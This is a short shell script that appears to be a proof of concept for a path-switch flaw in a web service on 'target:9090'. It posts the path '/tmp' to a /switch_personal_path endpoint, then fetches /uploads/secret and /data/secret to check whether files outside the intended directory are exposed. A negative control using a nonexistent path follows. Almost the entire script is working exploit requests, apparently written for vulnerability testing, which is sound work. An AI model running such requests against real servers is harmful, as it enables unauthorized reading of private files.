#!/bin/sh
set -x
curl -s -X GET -H 'Content-Type: application/json' -d '{"path":"/tmp"}' http://target:9090/switch_personal_path -w '\nswitch=%{http_code}\n'
echo "--- uploads/secret"
curl -s http://target:9090/uploads/secret -w '\nsecret=%{http_code}\n' | head -c 400
echo "--- data/secret"
curl -s http://target:9090/data/secret -w '\ndata=%{http_code}\n' | head -c 200
echo "--- negative control"
curl -s -X GET -H 'Content-Type: application/json' -d '{"path":"/nonexistent_zz"}' http://target:9090/switch_personal_path -w '\nneg=%{http_code}\n'
curl -s http://target:9090/uploads/secret -w '\nnegsecret=%{http_code}\n' | head -c 200
